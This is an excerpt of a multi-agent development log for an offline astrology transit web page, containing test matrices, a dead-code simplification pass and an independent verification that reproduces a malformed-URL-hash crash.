| C2 ΔT sign/magnitude (Critic A11) | `node tests/core.test.mjs` | ΔT(2026-11-15)=**75.589 s**; ΔT(1900-01-01)=**−2.759 s** | PASS |
| C3 houses (Rome) + polar suppression | `node tests/ephemeris.test.mjs` | Rome: `status=ok, system=Placidus, asc=321.436, mc=248.808`; Tromsø 69.65°N: `status=undefined`, reason "il sistema Placidus non è definito … |φ| ≥ 66,5°" | PASS |
| C4 time resolver | `node tests/core.test.mjs` | Rome 2024-03-31 02:30 → `gap`; 2024-10-27 02:30 → `ambiguous` with offsets **7200/3600**; 2024-07-01 12:00 → `ok` +7200 | PASS |
| C5 aspect detection (AC-28/29) | `node tests/core.test.mjs` | fixture set == expected 3 ids; wrap-around 359.5 vs 1.0 → 1 conjunction (orb 1.5); exactly at limit (2.0) → active; 2.0001 → inactive | PASS |
| C5 orb display (AC-30) | `node tests/core.test.mjs` | sextile orb `orb=2` (== \|58−60\|); `formatOrb(0.4234)` → `0,42°` | PASS |
| C5 ordering (AC-44) | `node tests/core.test.mjs` | orbs ascending `0.000,0.000,1.000,1.000,1.500`; identical id order across two calls | PASS |
| C5 NaN guard (Destroyer P3) | `node tests/core.test.mjs` | NaN instant → `status=error`; poisoned `Saturno` longitude → `status=error` reason "longitudine non disponibile per Saturno…" (not an empty sky) | PASS |
| C6 descriptions (AC-32/33) | `node tests/core.test.mjs` | 600/600 triples non-empty with all three slots, 0 duplicates; fluida 240, tesa 240; conjunction outcomes `coerente,dinamica,intensa` (≥2) | PASS |
| AC-27 truncation (Critic A2) | `node tests/core.test.mjs` | 29.999→"Ariete 29°59′"; 29.99999→same; 30.000→"Toro 0°00′"; 359.999→"Pesci 29°59′"; 0→"Ariete 0°00′"; 119.9999→"Cancro 29°59′"; 120→"Leone 0°00′" | PASS |
| Place list (AC-09) | `node tests/core.test.mjs` | 121 rows; 0 out-of-range coords; 0 invalid IANA zones | PASS |
| Static shipped-artifact checks (AC-02 surface, P5, seam, hash, notices) | `node tests/static.test.mjs` | 9 rows: no `<script src>`/`<link>`/`<img>`/`fetch`/`XHR`/`new Image`/`sendBeacon`/`WebSocket`/`@import`/`url(http`; exactly 1 anchor (the Wikipedia attribution link); CSP present; no `innerHTML`/`insertAdjacentHTML`/`outerHTML`/`document.write`; MIT + CC BY-SA notices; no "Antero Alli" | PASS |
| Contrast (AC-60, T10) | computed from the palette in Node (WCAG) | body 16.23:1; panel 17.40:1; primary button 6.57:1; notice 10.35:1; banner 8.04:1; small text 6.95:1; empty state 9.74:1 — all ≥ 4.5:1 | PASS |
| Page load, no console errors (AC-03 partial) | Edge headless `--dump-dom` + `--enable-logging=stderr` on the shipped file (243 KB DOM) | stderr contains only browser-internal lines (task-manager provider, "DevTools remote debugging is disallowed", "shutting down"); **no page `Uncaught`, no `CONSOLE:` from the page** | PASS |
| Diagram↔table identity (AC-54/55) | seed `tests/browser/seed.html` (1990-06-15 10:30, Roma), then `--dump-dom` + `node tests/browser/parse_dom.mjs` | wheel ids **13**, table ids **13**, sets identical `true`, orb mismatches `0`; first ids `T:Giove:congiunzione:Ascendente …` | PASS |
| Verification hook (AC-37, Destroyer P7) | `--dump-dom` with `#asof=2000-01-01T12:00:00Z` and with `#asof=abc` | valid → verifyBanner "ISTANTE DI VERIFICA — non è l'ora attuale. 2000-01-01 12:00:00 UTC", ids still match; invalid → persistent notice "Parametro #asof non valido o fuori dall'intervallo 1900–2100: ignorato.", page stays real-time | PASS |
| Wheel rendering / angle fidelity (AC-49) | `tests/browser/view_harness.html` in Edge (real browser), `getBBox`/attribute read-back | 4 transiting markers, max angle error **0.000°** | PASS |
| Glyph de-overlap (AC-59) | same harness, 7 markers incl. a 4-body cluster within 6° | all pairwise `getBBox` disjoint (boxes 16×16); lanes: 4 within cap 4 | PASS |
| Empty state (AC-41) | same harness with an empty snapshot | wheel shows "Nessun transito attivo" + `data-empty="true"`; table shows same + `data-empty="true"` | PASS |
| Diagram↔table identity in the harness (AC-54) | same harness | wheel ids == table ids (3/3) | PASS |
| Visual 1280×720 (AC-56) | `--screenshot --window-size=1280,720` → `tests/browser/shot-1280x720.png` | wheel fits, two-column layout, no horizontal page scroll, glyphs are monochrome symbols | PASS |
| Visual full wheel (AC-48/50/52) | `--screenshot --window-size=1280,1500` → `tests/browser/shot-wheel-1280.png` | 12 sign names+glyphs in order, Asc at 9 o'clock, natal ring inside / transit ring outside, legend, aspect lines with dash+label, table with all columns and a ≤0.5° highlighted row | PASS |
| Responsive (AC-57) | `--window-size=360,1100`; also measured `scrollWidth`/`innerWidth` | headless enforces ~504 px min: `SW=489 IW=504 BW=489` → no horizontal overflow at the enforced width; the CSS stacks fields below 560 px | PASS (at enforced width) / PENDING_HUMAN (true 360) |
| Interaction: click a table row → line+row highlighted, description panel shown; Esc clears; click a line → row highlighted | **SKIPPED — no browser-automation driver here (D6)**; handlers wired in `src/app.js` (`wireDelegation`, Esc listener) and the description panel renders from the Snapshot | `wireDelegation` is bound to `#tableHost` and `#wheelHost`; rows carry `tabindex=0` and Enter/Space handlers | SKIPPED → PENDING_HUMAN |
| AC-02 zero network | **SKIPPED — cannot be automated** (DevTools remote debugging disabled by policy; `--log-net-log` attempt not run to completion here) | static surface clean (see above) | SKIPPED → PENDING |
| Firefox (AC-01/AC-58) | **SKIPPED — Firefox not installed** | n/a | SKIPPED → PENDING_HUMAN |
| AC-03 full 10-minute idle run | **SKIPPED — time-boxed**; a short run is clean | short run PASS; 10-min run deferred | SKIPPED → PENDING_HUMAN |

**SKIPPED risks (as required):**
- *Interaction (AC-47/51/39):* risk = a wiring bug (e.g. click target not matched by `data-transit-id`) would leave the description panel empty or the wrong line highlighted. Mitigation: the same `data-transit-id` is used on both the SVG group and the table row (verified equal by `parse_dom`), and the panel is a pure function of the selected id from the Snapshot. Step 9 (or the owner) must perform the clicks.
- *AC-02:* risk = an unnoticed request at load. Mitigation: static surface has no request primitive and the CSP is `connect-src 'none'`, but only a network log proves it. Step 9 must do it.
- *Firefox:* risk = a different glyph/font fallback or a different `Intl`/tzdata result. Mitigation: the wheel depends on no exotic glyph and `Intl` is standard; Step 9/owner must still open it.

### Open questions for Owner
1. **D6 (still open).** Enable a browser-automation driver (or run the manual steps) so AC-47/51/39 and the 10-minute AC-03 run can be verified; otherwise they stay PENDING_HUMAN and the deliverable stays PROVISIONAL (Art. 16/20). Named owner: the operator.
2. **Place-list coverage (AC-09).** 121 rows now; the AC said "at least all Italian provincial capitals and all national capitals". Confirm whether to expand to all 107 provincial capitals (or GeoNames `cities15000`) at Step 9 while cross-checking zones (P9), or accept the current list plus the manual path.
3. **Manual-path soft notice threshold.** I raised the "possible 1-hour slip" notice from >1 h to **>2 h** because the 1 h threshold fired on a legitimate Rome summer birth (offset +2 vs longitude 12.5°E ≈ 1.17 h). Confirm 2 h, or drop the soft notice and rely on the AC-11 interpreted block.
4. **Firefox expectation for AC-01/AC-58.** Confirm the operator can open the file in Firefox, or accept a conditional acceptance with the glyph fallback (Latin names on the wheel) as the guarantee.

### Next step
Step 8 — OPTIMIZER, in a new session. This session wrote the deliverable and the `src/`, `tools/`, `tests/`, `vendor/` trees in `C:\projects\astr`, appended this Step 7 section, did not start Step 8, did not close the cycle, and did not commit to git.

## Step 8 — Optimizer

[OPTIMIZER]: Simplification pass for cycle 001. I read Steps 1–7 in full (A1–A13, AC-01…AC-61, the UX Coherence Checks, D1–D6 and the D5 revision, Critic A1–A12/M1–M6, Destroyer P1–P15 and the seven acceptance conditions), `agents/06-optimizer.md`, the Step 8 section of `protocols/operational-cycle.md`, the validation matrix note, and the actual deliverable (`transiti.html`) and its sources (`src/*.js`, `src/page.css`, `src/page.template.html`, `tools/`, `tests/`). I ran the Builder's build tool and all three Node test suites, and I re-ran the headless browser DOM check and the in-browser view harness, **before and after** the changes below. I did not touch the astronomy, did not remove any feature or acceptance criterion, did not add functionality, did not start Step 9, did not close the cycle and did not commit.

**Default question applied:** "what can we remove without losing value?" — counted modules, dependencies, lines, decisions and moving parts. The Builder's solution is already lean (9 pure-core/view source files, one vendored MIT dependency, no runtime build, no framework). The accidental complexity I found is **dead code and dead state**, not structure. Essential complexity (ephemeris, Placidus, `Intl` time resolution, the SVG view, the atomic snapshot swap) was left intact.

**Confidence:** High on the removals (every one is a symbol with zero read sites, verified by grep and by unchanged test outcomes). High on the structural verdict (no defect found in the design; the only structural items are deliberate and kept). Medium on the one flagged-but-unchanged robustness item below, which I did not act on because it is a behaviour change, not a simplification.

**Assumptions:**
- D1–D6 stand as recorded (D5 revised: Wikipedia only, no Alli). The shipped artifact stays the single file `transiti.html`, built by `tools/build.mjs`, verified by `tests/*.test.mjs` and `tests/browser/`.
- The Builder's test harness is the verification oracle: `node tools/build.mjs`, `node tools/core.test.mjs`, `node tests/ephemeris.test.mjs`, `node tests/static.test.mjs`, plus `--dump-dom` + `tests/browser/parse_dom.mjs` and `tools/make_view_harness.mjs`.
- "Dead" means: defined but never read/exported-and-never-consumed, confirmed by search over `src/`, `tools/` and `tests/`.
- No acceptance criterion is changed, so nothing returns to the Product Owner.

### Optimization findings

| Element | Issue | Action |
|---|---|---|
| `src/data.js` — `ORB_TABLE` constant | Defined and exported but read nowhere. The orb table actually displayed for AC-30 is hardcoded in `src/page.template.html` (footer). Two copies of the same convention = a duplicate source of truth that can drift. | **Removed** the unused JS copy; the template copy (the one the user sees) remains the single source. |
| `src/data.js` — `indexByNum(list)` | Helper defined, never called and never exported (only `BODY_BY_KEY` / `ASPECT_BY_KEY` are consumed). | **Removed** (function deleted). |
| `src/data.js` — `SIGN_BY_KEY` export | `indexByKey(SIGNS)` computed and exported but never read (`format.js` uses `D.SIGNS[idx]` directly). | **Removed** the export (and its `indexByKey(SIGNS)` call). |
| `src/engine.js` — `signedWrap(x)` | Wrapper defined and exported; zero call sites (the aspect engine uses `shortestArc`). | **Removed** (function and export). |
| `src/app.js` — `state.job` | Write-only state field: assigned in `computeFromBirth`, never read. | **Removed** (field and assignment). |
| `src/app.js` — `state.lastOkMs` | Write-only state field: assigned in `tick()`, never read. It was the placeholder for the Step-3 120 s watchdog; that watchdog was never wired. | **Removed** (field and assignment). The watchdog described in Step 3 does not exist in the shipped code; the stale overlay is driven by `state.staleSince` on each failed tick, which is the behaviour that *is* implemented. Flagged, not built (building it would be new functionality). |
| `view.js` / `houses.js` / `format.js` / `timeres.js` — extra internal-only exports (`thetaFor`, `polar`, `ASPECT_STYLE`; `ascMcRaw`, `placidus`, `dAng`, `norm360`; `format.norm360`; `timeres.wallFields`) | Public surface not consumed by any test, tool or shipped caller. | **Kept** — see "What was preserved and why" (cheap Step-9 seams; removing them is cosmetic and could take away a hook the Scientist will use). |
| `src/app.js` — duplicated `norm360` (×4) and `pad2` (×3) across modules | Duplication of two-line helpers. | **Kept** — consolidating needs a shared module plus a load-order dependency; module count would rise from 9 to 10 and the moving parts are unchanged. Each file staying self-contained is the more boring choice for this size. |
| `src/data.js` — `SOURCE.label/url/notice` | Three fields of the source descriptor are currently unused (the footer hardcodes the Wikipedia attribution). | **Kept** — they are the shape of the D5 pluggable-source seam the operator explicitly asked to preserve; removing them would shrink the seam. |
| `src/view.js` — full SVG + table rebuild every 30 s | Rebuilds the whole wheel and table each tick. | **Kept** — deliberate; it is what makes AC-55 (no half-updated wheel/table) hold by construction (Critic A10 resolved to "full fragment swap"). 12 signs + 12 cusps + ≤22 markers + ≤100 lines is negligible, and the 10-body snapshot measured 0.18 ms (Step 3). |
| `src/data.js` — 121-row place list (≈5 KB) | Data volume. | **Kept** — AC-09 coverage; trimming would risk the criterion. |
| `src/app.js` — `parseHashInstant()` uses `decodeURIComponent(m[1])` | A malformed percent-escape in `#asof` (e.g. `transiti.html#asof=%`) throws an **uncaught `URIError`**; I reproduced it in headless Edge: the banner reads "Errore imprevisto: Uncaught URIError: URI malformed" instead of the intended graceful "Parametro #asof non valido … ignorato" notice, and `boot()` aborts before the stored-chart computation. Destroyer P7 asked for the hook's instant to be validated; `Date.parse` never throws, so the validation covers values but not malformed encoding. | **Proposal only — not changed.** This is a robustness fix (add a `try/catch` around the decode), which *adds* code and changes behaviour; it is outside the Optimizer's mandate (not a simplification). Flagged to Step 9: test `#asof=%`, `#asof=%ZZ`, `#asof=abc` on the shipped file; the fix belongs to the Builder/Step 9. No AC changes. |

### Revised proposal

**The Builder's solution, minus six dead symbols/state fields.** Nothing structural changes; the module graph, the C2 seam, the one-snapshot data flow and the SVG view are unchanged. The Builder's Step 7 plan is otherwise accepted as the working solution going into Step 9.

Shipped artifact and inventory (unchanged except as noted):
- `transiti.html` — one self-contained page. Size **212,180 → 211,473 bytes** (−707 B); SHA-256 **`55198C…C6F4E31` → `84BED3…7AC32FE5`**.
- `vendor/astronomy.browser.min.js` — MIT library 2.1.19, embedded verbatim; SHA-256 unchanged (`F41139…D7769D14E6`). **The one dependency carries its weight**: it is the ephemeris, it is required by AC-22, and it is isolated behind C2.
- `src/` — 9 files, layer order **unchanged**: `data.js`, `ephemeris.js`, `houses.js`, `timeres.js`, `format.js`, `describe.js`, `engine.js`, `view.js`, `app.js` (+ `page.css`, `page.template.html`). Removals only:
  - `data.js`: −`ORB_TABLE` (≈6 lines), −`indexByNum` (≈5 lines), −`SIGN_BY_KEY` export.
  - `engine.js`: −`signedWrap` (function + export).
  - `app.js`: −`state.job`, −`state.lastOkMs` (fields + the two assignments).
- `tools/`, `tests/` — unchanged tooling; `tests/browser/view_harness.html` regenerated from the current core (dev artifact, not shipped).
- Build: `node tools/build.mjs`; verify: `node tests/core.test.mjs && node tests/ephemeris.test.mjs && node tests/static.test.mjs`; browser: `--dump-dom` + `tests/browser/parse_dom.mjs`, and `node tools/make_view_harness.mjs` + the harness page.

**Measured before/after (all executed in this session):**

| Check | Before | After | Verdict |
|---|---|---|---|
| `node tools/build.mjs` | 212,180 B, sha `55198C…C6F4E31`, vendor sha `F41139…D7769D14E6`, seam OK | 211,473 B, sha `84BED3…7AC32FE5`, vendor sha `F41139…D7769D14E6`, seam OK | PASS (−707 B) |
| `node tests/core.test.mjs` | 36 PASS / 0 FAIL | 36 PASS / 0 FAIL | unchanged |
| `node tests/ephemeris.test.mjs` | 6 PASS / 0 FAIL; worst 0.02183° (Luna @ 2100-12-31) | 6 PASS / 0 FAIL; worst 0.02183° (Luna @ 2100-12-31) | identical worst error; `ephemeris.js` and `houses.js` **not touched** |
| `node tests/static.test.mjs` | 9 PASS / 0 FAIL | 9 PASS / 0 FAIL | unchanged |
| `--dump-dom` + `parse_dom.mjs` (AC-54/55) | wheel 13 / table 13, sets identical, 0 orb mismatches, no console errors | wheel 13 / table 13, sets identical, 0 orb mismatches, no console errors | PASS, identical |
| view harness (AC-49/59/41) | (regenerated) | ids 3/3 identical; AC-49 max angle error 0.000°; AC-59 7 markers, 0 overlaps; AC-41 empty state both containers | PASS |

No code change was made that could not be verified; the only unverified item is the malformed-`#asof` proposal above, which I deliberately did not change.

### What was preserved and why

- **The astronomy (essential complexity, do not touch).** `src/ephemeris.js` and `src/houses.js` are byte-for-byte unchanged. They are the accuracy evidence (0.0218° worst, 4.5× inside A9) and the highest-risk code to "optimize" for nothing. Verified: the ephemeris test's worst error is identical before and after.
- **Every safeguard the Critic/Destroyer required, kept in full:** no `innerHTML`/`insertAdjacentHTML`/`outerHTML`/`document.write`; `Astronomy.` confined to `src/ephemeris.js` (static test count 12, all in the adapter); schema validation of the stored record with `__proto__`/`constructor` rejection and no deep-merge; finite-checks making NaN a **visible** error, never an empty sky; floored (truncated) arcminutes for AC-27; the `data-transit-id` link on both wheel and table; the D5 `source` seam (`describeTransit` → `{text, nature, source}` + `data-source` + the footer source line). None of these was a simplification candidate and none was weakened.
- **The internal-only exports in `view.js`/`houses.js`/`format.js`/`timeres.js`.** They cost nothing and are plausible measurement hooks for Step 9 (e.g. `view.thetaFor`/`polar` for the AC-49 angle check, `houses.placidus` for AC-25/26 spot checks). Removing them is cosmetic; keeping them is the safer, boring choice.
- **`SOURCE.label/url/notice`.** Part of the pluggable-source seam the operator asked to keep (D5 revision); removing them would reduce future pluggability for no present gain.
- **Duplicated `norm360`/`pad2` helpers.** Kept: a shared util module would add a module and a load-order dependency — more moving parts, not fewer.
- **Full-snapshot rebuild every tick.** Kept: it is the mechanism that guarantees AC-55; replacing it with keyed patching would add the very interleaving risk Critic A10 warned about.
- **The 121-row place list, orb table (visible copy in the template), `Intl`-based resolver, Placidus iteration, SVG view, `#asof`/`Astr.verify` hook, `localStorage` schema, CSP.** All kept; each maps to a Must-have or Should-have AC and each was independently reviewed by Steps 5–6. The only orbital change is that the AC-30 table now has a single copy (the template), not two.

**No acceptance criterion was altered and nothing is returned to the Product Owner.** The one flagged item (malformed `#asof` → uncaught `URIError`) is a robustness proposal for Step 9/the Builder, not an AC change.

### Next step

Step 9 — SCIENTIST, in a new session. The revised working solution is the Builder's `transiti.html` with the six dead symbols removed and the build re-verified as above. This session changed only `src/data.js`, `src/engine.js`, `src/app.js`, rebuilt `transiti.html`, and regenerated `tests/browser/view_harness.html`; it did not touch the astronomy, did not start Step 9, did not close the cycle, and did not commit to git.

## Step 9 — Scientist

[SCIENTIST]: Independent verification of cycle 001. I did not build the deliverable. I read Steps 1–8, `agents/08-scientist.md`, the Step 9 section of `protocols/operational-cycle.md`, `memory/validation/validation_matrix.md` (T1–T11), and Constitution Art. 5, 16, 17, 20, 24. I re-ran the Builder's tests myself (not quoted from their summaries), and I looked specifically for ways the page could be **wrong**: a dense accuracy sweep against two references, a malformed-input attack on the verification hook, an edge case in the manual input path, and an independent cross-check of the bundled place data. Scratch only under `C:\Users\U422756\AppData\Local\Temp\opencode\sci9`; the deliverable and `src/` were not modified. Two scripts were run against a **copy** of `transiti.html` in scratch with a test-only driver appended, to exercise code paths that need an event (form submit) with no browser-automation driver available.

**Confidence:** High on the accuracy result, the two reproduced defects, the houses, time resolution, retrograde, applying/separating and place data (all directly observed). Medium on the rendering/consistency items observed headlessly (screenshots/DOM, no interactive driver). Low on nothing in the verified set; the unverified set is stated explicitly and is not claimed.

**Assumptions:**
- The artefact under test is the Optimizer's build: `transiti.html`, 211,473 bytes, SHA-256 `84BED371…7AC32FE5`; vendor blob `F41139A8…D7769D14E6` (both recomputed this session and matched).
- "The page's own core" means `src/ephemeris.js`, `src/houses.js`, `src/engine.js`, `src/describe.js` loaded unmodified through `tests/harness.mjs` (the same plain scripts the page embeds); the accuracy of a re-implementation was **not** accepted as a proxy.
- References: JPL Horizons API (`ssd.jpl.nasa.gov/api/horizons.api`, `QUANTITIES=31`, geocentric `CENTER=500@399`, `CAL_FORMAT=JD`, retrieved 2026-11-15; Horizons labels `TLIST` before 1962 as UT1 and after as UTC) and Swiss Ephemeris 2.10.03 npm `sweph`, `SEFLG_MOSEPH`, **not distributed** (test reference only). Horizons and Moshier share JPL ancestry (Critic A3), so I added a third, independent anchor: two published Meeus worked examples (Moon ex. 47.a, Sun ex. 25.a), explicitly labelled as such.
- Where the page takes a UTC instant and Swiss `calc()` takes ET, I fed Swiss `JD_ET = JD_UT + ΔT_page` (the page's own Espenak–Meeus ΔT) so the comparison isolates theory; for Horizons I used its UT interpretation, which is what the page really supplies. Both time scales are stated per result.
- DevTools remote debugging is disabled by policy on this machine; no browser-automation driver exists (D6 undecided). Interaction and Firefox items are therefore PENDING_HUMAN, not verified.

### Claims verified

| # | Claim (source) | Method | Result | Confidence |
|---|----------------|--------|--------|-----------|
| 1 | AC-22/AC-23: page longitudes ≤ 0.1° vs independent references at ≥50 instants incl. the 4 AC-23 instants and the run instant | Experiment: 75 instants × 10 bodies, page core vs **live JPL Horizons** (UT) and vs **Swiss Ephemeris Moshier** (TT-matched) | VERIFIED. Worst vs Horizons **0.02357° (Luna @ 2100-12-31)**; worst vs Swiss **0.00585° (Nettuno @ 2088)**. All ≤ 0.1°. | High |
| 2 | Critic A3(b): Approach A needed a dense sweep, not 404 sparse samples | Experiment: **20,000** golden-ratio instants 1900–2100, page core vs Swiss (TT-matched) | VERIFIED. Worst **0.00585° (Nettuno)**; **0** instants exceeded 0.05°; **0** exceeded 0.1°. | High |
| 3 | Critic A3(a): independence — add a genuinely independent anchor | Comparison: Meeus worked examples (Moon 1992-04-12 00:00 TD = 133.1627°; Sun 1992-10-13 00:00 TD ≈ 199.909°) | VERIFIED. Page: Moon 133.1666° (Δ 0.0039°), Sun 199.9060° (Δ 0.0030°), well inside 0.1°. | Medium-High |
| 4 | AC-22 at the two range ends (Critic A1): 1900 and 2100 specifically | Included as explicit instants in the 75-instant set and the 20,000-instant sweep | VERIFIED. 1900-01-01 all bodies ≤ 0.0017° vs Horizons; 2100-12-31 worst 0.0218° (Luna), the maximum of the whole sweep. | High |
| 5 | AC-24: natal positions ≤ 0.1° vs an independent source for 2 charts incl. one DST offset | Experiment: Roma 1990-06-15 10:30 (+2 DST) and New York 1975-01-20 03:15 (−5) computed by `computeNatal`, compared to Swiss | VERIFIED. Worst **0.00913° (Luna, Roma)** and **0.00653° (Luna, NY)** — an upper bound, since Swiss was fed the UT instant. | High |
| 6 | AC-25/AC-26: Asc/MC/cusps ≤ 0.1° vs an independent source at 3 locations incl. S-hemisphere and >55°N | Experiment: page `computeHouses` vs Swiss `houses(jd_ut,lat,lon,'P')` at Roma, Sydney, Reykjavík, 5 instants each | VERIFIED. Max Asc **0.0004°**, max MC **0.0005°**, max cusp **0.0005°**. | High |
| 7 | AC-15: Placidus undefined at polar latitude → visible message, planets still shown | Browser observation (instrumented copy) + Node core | VERIFIED. At 69.65°N the page returns `status=undefined` with reason "…Placidus non è definito alle latitudini polari (|φ| ≥ 66,5°)"; message rendered; no invented cusps. | High |
| 8 | AC-12/AC-13/AC-14: input validation and DST gap/ambiguity are visible | Browser observation (instrumented copy, headless Edge) | VERIFIED. Date 1850 → range message; lat 99 → latitude message; Rome 2024-03-31 02:30 → "l'ora locale non esiste…"; Rome 2024-10-27 02:30 → "usata la PRIMA occorrenza, UTC+2:00" + second occurrence named. | High |
| 9 | AC-17: unknown time → no Asc/MC/houses, natal Moon excluded, transits still shown | Browser observation (seeded profile) via DOM | VERIFIED. 9 natal points (Moon excluded), no Asc/MC markers, "Ora sconosciuta" note, 10 transiting bodies and 10 table rows still present. | High |
| 10 | AC-31: retrograde flag matches an independent reference; Sun/Moon never retrograde | Experiment vs Swiss `SEFLG_SPEED` | VERIFIED. **10/10** agreement at 2026-11-15 12:00 UT (Saturno/Urano/Nettuno retrograde); Sun/Moon forced non-retrograde. | High |
| 11 | AC-34: applying/separating matches a reference | Experiment vs Swiss longitudes 1 min later | VERIFIED. **13/13** transits agree at the same instant. | High |
| 12 | AC-32/AC-33: descriptions specific, traceable to the named keyword table; ≥15 triples checked | Experiment on 15 pseudo-random triples + full-uniqueness scan | VERIFIED. 15/15 contain the three slots and the correct `nature`; 600/600 triples unique; source `wikipedia-en-astrology`. (Traceability, **not** astrological correctness — A13.) | High |
| 13 | AC-27/AC-28/AC-29/AC-30/AC-44: sign/degree truncation, aspect limit, completeness, orb display, ordering | Re-ran `tests/core.test.mjs` (36 PASS / 0 FAIL) + `tests/ephemeris.test.mjs` (6 PASS) + `tests/static.test.mjs` (9 PASS) myself | VERIFIED (PASS). | High |
| 14 | AC-54/AC-55: diagram set == table set, same orbs/descriptions, at ≥3 instants | Browser observation: seeded page at 4 instants + `parse_dom.mjs` | VERIFIED at 2000-01-01, 2026-11-15, 2050-01-01, 2100-12-31: ids identical, **0 orb mismatches** (12/13/10/14 ids). | High |
| 15 | AC-54 (no-active-transit case) + AC-41 empty state | Re-ran `tools/make_view_harness.mjs` + view harness in headless Edge | VERIFIED. Harness: ids 3/3 identical; both containers show "Nessun transito attivo" and `data-empty="true"`. | High |
| 16 | AC-49/AC-59: marker angle fidelity; no glyph-box overlap on a ≥4-body cluster | Re-ran the view harness (my own observation) | VERIFIED. Max marker angle error **0.000°**; 7 markers incl. a 4-body cluster, **0** pairwise `getBBox` overlaps. | High |
| 17 | AC-35: positions/list recalculate automatically within 60 s with no action | Browser observation under `--virtual-time-budget=65000` | VERIFIED (mechanism). In 3 s of real time the page clock/instant advanced **62 s** and re-rendered, i.e. the 30 s `setTimeout` chain fired; no user action. Real-clock 60 s cadence not separately watched (see not-verified). | Medium-High |
| 18 | AC-36: a transit entering/leaving its orb appears/disappears in **both** containers | Experiment: boundary found by the core, then browser observation either side | VERIFIED. `T:Marte:congiunzione:Ascendente` present in **both** at 16:08:00 UT (orb 1.9998°), absent from **both** at 16:09:00 UT, 12 other transits unchanged in both. | High |
| 19 | AC-37: a valid verification instant renders and is visibly flagged | Browser observation `#asof=2000-01-01T12:00:00Z` | VERIFIED. Red banner "ISTANTE DI VERIFICA — non è l'ora attuale. 2000-01-01 12:00:00 UTC"; chart rendered; `document.title` set. | High |
| 20 | AC-58 (Edge/Chrome): glyphs render legibly, as text, not emoji, inside SVG | Browser observation: 1280×1500 screenshot + DOM codepoint audit | VERIFIED for Edge 157 / Chrome 157. Signs show Latin name + glyph; wheel markers are numbered discs; **60 × U+FE0E**, **0 × U+FE0F**, CSS `font-variant-emoji: text`; screenshot shows monochrome symbols. | High (Edge/Chrome) |
| 21 | AC-60: text contrast ≥ 4.5:1 | Measurement: WCAG formula over the CSS palette | VERIFIED. 14 pairs; minimum **5.74:1** (house cell #666 on #fff), all ≥ 4.5:1. | High |
| 22 | AC-03 (real-time path): no page console errors over ~10 min with a chart displayed | Browser observation: headless Edge, real time, 646 s | VERIFIED for this path. 0 page `CONSOLE`/`Uncaught` lines; only browser-internal and one extension line. | High |
| 23 | Destroyer P9: every bundled place row's zone is correct and coordinates are sound | Comparison vs `tz-lookup` (CC0) and GeoNames `cities15000` | VERIFIED. 121/121 rows have valid IANA zones; 120/121 match `tz-lookup` exactly (the 1 difference is Kyiv, a retired-alias vs canonical name); every row is within **14.7 km** of the same-named, same-zone GeoNames city. | High |
| 24 | AC-40: a computation/clock failure shows a visible banner, never a silent empty sky | Browser observation (malformed hash) + re-ran the core NaN fixtures | VERIFIED. Failures surface a banner; `computeSnapshot` returns `status:'error'` on a NaN longitude (core test PASS), not zero transits. | High |
| 25 | AC-02 surface (static) and CSP: no request primitives in the file | Re-ran `tests/static.test.mjs` (9 PASS) + read the built file | VERIFIED (static only). No `<script src>`/`<link>`/`<img>`/`fetch`/`XHR`/`sendBeacon`/`WebSocket`/`@import`; 1 user-clickable anchor; CSP present. **This is not the network-log proof (see AC-02, not verified).** | High (static) |

### Verification details

**Accuracy (claims 1–4).** I loaded the page core through `tests/harness.mjs` and ran `Astr.ephemeris.eclipticLongitude` for 75 instants: the four AC-23 instants (1900-01-01 00:00 UT, J2000.0 as 2000-01-01 12:00 UT, 2050-01-01 00:00 UT, 2100-12-31 00:00 UT), the instant of the run (2026-11-15 09:40:45 UT), and 71 golden-ratio-spaced instants explicitly including 1900-01-01 and 2100-12-31. For each instant and body I compared against (a) a live Horizons `QUANTITIES=31` query with `TLIST` in JD UT, and (b) Swiss `SEFLG_MOSEPH` fed `JD_UT + ΔT_page`. Per-body worst vs Horizons / vs Swiss: Sole 0.00148/0.00036, Luna **0.02357**/0.00075, Mercurio 0.00252/0.00218, Venere 0.00460/0.00461, Marte 0.00213/0.00179, Giove 0.00272/0.00267, Saturno 0.00351/0.00368, Urano 0.00306/0.00312, Nettuno 0.00519/**0.00585**, Plutone 0.00235/0.00279. The single worst value in the whole exercise is **0.02357° (Luna at 2100-12-31)**, i.e. **4.2× inside the 0.1° tolerance**. That Moon residual is a **time-scale** effect, not a theory error: against Swiss at the same TT it is 0.00075°, and the dense sweep's Moon maximum is 0.00120°; the difference is the page's ΔT model versus Horizons' ΔT near 2100 (Architect R1 confirmed). At the run instant the worst body was Nettuno 0.00338°. The **20,000-instant dense sweep** against Swiss gave worst 0.00585° (Nettuno) with **no** instant above 0.05°, which is the dense evidence Critic A3(b) asked for. **Independence (Critic A3/M3):** Horizons and Moshier share JPL ancestry, so their agreement cannot catch a shared JPL/theory bias; I therefore also checked the two published Meeus examples — a third chain (ELP/VSOP as tabulated by Meeus) — and the page matches them to 0.003–0.004°.

**The malformed-`#asof` defect (AC-03, AC-37 — FAILED).** `parseHashInstant` does `decodeURIComponent(m[1])` with no `try/catch`. Loading `transiti.html#asof=%` and `transiti.html#asof=%ZZ` in **headless Edge 157.0.4341.60 and headless Chrome 157.0.8103.51** produced, in both, a browser log line `INFO:CONSOLE … "Uncaught URIError: URI malformed"` (source `file:///C:/projects/astr/transiti.html` line 2278) and the rendered red banner `Errore imprevisto: Uncaught URIError: URI malformed`. With a stored natal record present, this aborts `boot()` at `parseHashInstant` **before** `computeFromBirth(storedToBirth(stored))`, so the stored chart is **not** drawn (0 transit markers in `#wheelHost` and `#tableHost`). Controls: no hash → no page error; `#asof=abc` → no error, page stays real-time (graceful); `#asof=2000-01-01T12:00:00Z` → correct verification banner and chart. So the Optimizer's flagged bug is **reproduced**, and it is a genuine **Must-have AC-03 violation** ("no errors or uncaught exceptions on load") reached through the AC-37 mechanism, and a partial AC-37 failure (the graceful rejection covers parseable-but-out-of-range values, not malformed percent-encoding). AC-40 still holds: the failure is *visible*.

